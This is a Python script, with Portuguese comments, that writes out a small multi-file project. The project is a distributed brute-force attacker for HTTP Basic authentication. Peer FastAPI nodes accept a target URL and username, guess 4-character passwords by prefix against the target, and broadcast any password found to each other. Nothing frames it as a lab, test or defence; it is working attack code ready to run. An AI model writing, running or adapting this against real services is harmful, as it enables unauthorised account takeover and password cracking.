from pathlib import Path

# Estrutura dos arquivos que serão criados
files = {
    "main.py": """
from fastapi import FastAPI
from pydantic import BaseModel
from state import state
from utils import broadcast_found
import threading
from attacker import run_attack

app = FastAPI()

class TargetRequest(BaseModel):
    url: str
    username: str

class FoundRequest(BaseModel):
    password: str

@app.post("/target")
def set_target(target: TargetRequest):
    if state["running"]:
        return {"status": "already_running"}
    state["url"] = target.url
    state["username"] = target.username
    state["running"] = True
    thread = threading.Thread(target=run_attack)
    thread.start()
    return {"status": "attack_started"}

@app.get("/stats")
def stats():
    return {
        "prefix": state["prefix"],
        "attempts": state["attempts"],
        "found": state["found"],
        "password": state["password"]
    }

@app.post("/found")
def receive_found(data: FoundRequest):
    if not state["found"]:
        state["found"] = True
        state["password"] = data.password
        print(f"[STOP] Outro nó encontrou a senha: {data.password}")
    return {"status": "ok"}

@app.get("/network")
def network():
    return {"peers": state["peers"]}
""",
    "state.py": """
state = {
    "url": None,
    "username": None,
    "prefix": None,
    "attempts": 0,
    "found": False,
    "password": None,
    "running": False,
    "peers": [
        "http://localhost:8001",
        "http://localhost:8002"
    ]
}
""",
    "attacker.py": """
import requests
import string
import base64
from itertools import product
from time import sleep
from state import state
from utils import broadcast_found

def gerar_auth(username, password):
    cred = f"{username}:{password}".encode("utf-8")
    b64 = base64.b64encode(cred).decode("utf-8")
    return {"Authorization": f"Basic {b64}"}

def run_attack():
    charset = string.ascii_lowercase + string.digits
    prefixes = list(charset)

    port = int(state['url'].split(":")[-1])
    idx = port % len(prefixes)
    state["prefix"] = prefixes[idx]

    for combo in product(charset, repeat=4):
        guess = ''.join(combo)
        if not guess.startswith(state["prefix"]):
            continue
        if state["found"]:
            break
        state["attempts"] += 1
        headers = gerar_auth(state["username"], guess)
        try:
            r = requests.get(state["url"], headers=headers)
            if r.status_code == 200:
                print(f"[FOUND] Senha: {guess}")
                state["found"] = True
                state["password"] = guess
                broadcast_found(guess)
                break
        except:
            pass
        sleep(0.05)
""",
    "utils.py": """
import requests
from state import state

def broadcast_found(password):
    for peer in state["peers"]:
        try:
            requests.post(f"{peer}/found", json={"password": password})
        except:
            pass
""",
    "requirements.txt": """
fastapi==0.115.12
uvicorn==0.34.3
requests==2.31.0
"""
}

# Criar diretório base
base_dir = Path("/mnt/data/peer")
base_dir.mkdir(parents=True, exist_ok=True)

# Salvar os arquivos
for filename, content in files.items():
    with open(base_dir / filename.strip(), "w") as f:
        f.write(content.strip())

# Retornar caminho para o user
base_dir
